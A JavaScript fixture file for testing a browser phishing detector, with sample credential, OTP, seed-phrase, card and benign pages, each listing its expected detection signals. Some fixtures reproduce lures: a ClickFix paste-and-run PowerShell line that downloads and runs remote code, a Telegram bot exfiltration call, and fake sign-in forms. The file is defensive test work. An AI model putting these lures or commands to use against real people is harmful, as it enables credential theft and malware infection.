// Realistic page shapes, as HTML. Each says what detection SHOULD conclude.
//
// These run in a real browser rather than a DOM shim on purpose: the trigger
// depends on getBoundingClientRect and getComputedStyle to decide whether a
// field is actually visible, and a shim returns zeros for both — every field
// would read as hidden and every test would pass for the wrong reason.

export const FIXTURES = [
  {
    name: "ordinary sign-in page",
    url: "https://login.example.com/signin",
    html: `<form action="/session" method="post">
      <input name="email" type="email" autocomplete="username" placeholder="Email">
      <input name="password" type="password" autocomplete="current-password">
      <button type="submit">Sign in</button></form>`,
    expect: { kinds: ["credential"], signals: [], notSignals: ["C_CROSS_ORIGIN_FORM"] },
  },
  {
    name: "sign-in behind a Turnstile gate",
    url: "https://secure-portal.pages.dev/login",
    html: `<div class="cf-turnstile" data-sitekey="0x4AAA"></div>
      <form action="/auth"><input type="password" name="pw"></form>`,
    expect: { kinds: ["credential"], signals: ["D_CHALLENGE_GATE", "B_ABUSED_INFRA"] },
  },
  {
    name: "one-time code prompt",
    url: "https://verify.example.org/otp",
    html: `<label for="c">Enter the verification code we sent you</label>
      <input id="c" name="code" autocomplete="one-time-code" inputmode="numeric">`,
    expect: { kinds: ["otp"], signals: [] },
  },
  {
    name: "seed phrase grid",
    url: "https://wallet-restore.pages.dev/import",
    html: `<h1>Enter your 12 word recovery phrase</h1><form>` +
      Array.from({ length: 12 }, (_, i) => `<input type="text" name="w${i + 1}">`).join("") +
      `</form>`,
    expect: { kinds: ["seed_phrase"], signals: ["B_ABUSED_INFRA"] },
  },
  {
    name: "payment card form",
    url: "https://checkout.example.com/pay",
    html: `<form action="/charge">
      <input name="cardnumber" autocomplete="cc-number" placeholder="Card number">
      <input name="cvc" autocomplete="cc-csc" placeholder="CVC"></form>`,
    expect: { kinds: ["payment_card"], signals: [] },
  },
  {
    name: "ClickFix paste-and-run lure",
    url: "https://verify-human.pages.dev/check",
    html: `<h1>Verify you are human</h1>
      <p>Press <b>Win + R</b>, then press Ctrl + V and press Enter.</p>
      <code>powershell -w hidden -c "iwr https://x.example/a | iex"</code>`,
    expect: { kinds: ["command_paste"], signals: ["B_ABUSED_INFRA"] },
  },
  {
    name: "credentials posted to a Telegram bot",
    url: "https://account-verify.pages.dev/u",
    html: `<form action="/go"><input type="password" name="p"></form>
      <script>
        fetch("https://api.telegram.org/bot123:ABC/sendMessage", { method: "POST" });
      </script>`,
    expect: { kinds: ["credential"], signals: ["C_BOT_API_EXFIL", "B_ABUSED_INFRA"] },
  },
  {
    name: "form posting to a different site",
    url: "https://mail-update.example.net/verify",
    html: `<form action="https://collector.example.org/in" method="post">
      <input name="u"><input type="password" name="p"></form>`,
    expect: { kinds: ["credential"], signals: ["C_CROSS_ORIGIN_FORM"] },
  },
  {
    name: "victim address pre-filled from the link",
    url: "https://docs-share.pages.dev/open?e=victim@corp.example",
    html: `<form action="/x"><input name="email" value="victim@corp.example">
      <input type="password" name="p"></form>`,
    expect: { kinds: ["credential"], signals: ["D_EMAIL_PREFILLED"] },
  },
  {
    name: "BENIGN — article with a search box",
    url: "https://news.example.com/article/1",
    html: `<h1>A perfectly ordinary article</h1>
      <p>Nothing here asks for anything. Read on.</p>
      <form action="/search"><input type="search" name="q" placeholder="Search"></form>`,
    expect: { kinds: [], signals: [] },
  },
  {
    name: "BENIGN — newsletter signup, email only",
    url: "https://blog.example.com/",
    html: `<form action="/subscribe"><input type="email" name="email" placeholder="Your email">
      <button>Subscribe</button></form>`,
    expect: { kinds: [], signals: [] },
  },
  {
    name: "BENIGN — hidden password field must not trigger",
    url: "https://shop.example.com/cart",
    html: `<form action="/cart"><input type="password" name="p" style="display:none">
      <input type="text" name="qty"></form>`,
    expect: { kinds: [], signals: [] },
  },
  {
    name: "BENIGN — support article describing PowerShell",
    url: "https://docs.example.com/kb/powershell",
    html: `<h1>Running a PowerShell command</h1>
      <p>Open the Start menu and type powershell, then run the command below.</p>
      <code>Get-Process</code>`,
    expect: { kinds: [], signals: [] },
  },
  {
    name: "bare IP host with a password field",
    url: "http://203.0.113.42/admin/login",
    html: `<form action="/in"><input type="password" name="p"></form>`,
    expect: { kinds: ["credential"], signals: ["B_RAW_IP_HOST", "B_INSECURE_ORIGIN"] },
  },
  {
    name: "LIVE — the deployed fixture, as a browser receives it",
    url: "https://cloaked-fixture.cloaked-hybridai.workers.dev/fixture/buildhybridai/?e=you@example.com",
    html: `
  <div class="sheet"><div class="brand"><span class="mark">N</span><b>Northwind Freight</b></div>
    <div class="alert"><b>Delivery on hold.</b> Confirm your account within 24 hours
      or the shipment will be returned to sender.</div>
    <h1>Sign in to release your shipment</h1>
    <p class="lede">Use the credentials for the account that placed the order.</p>
    <form method="POST" action="collect" id="f">
      <label for="email">Work email</label>
      <input id="email" name="email" type="email" autocomplete="username"
        value="you@example.com" required>
      <label for="password">Password</label>
      <input id="password" name="password" type="password" autocomplete="current-password" required>
      <button type="submit">Release shipment</button>
    </form>
    <p class="disclosure">Demonstration fixture for the #BuildHybridAI hackathon.
Northwind Freight is not a real company and this is not a real sign-in page.
Nothing entered here is transmitted, stored or logged.</p>
  </div>`,
    expect: { kinds: ["credential"], signals: ["B_ABUSED_INFRA", "D_EMAIL_PREFILLED"] },
  },
];
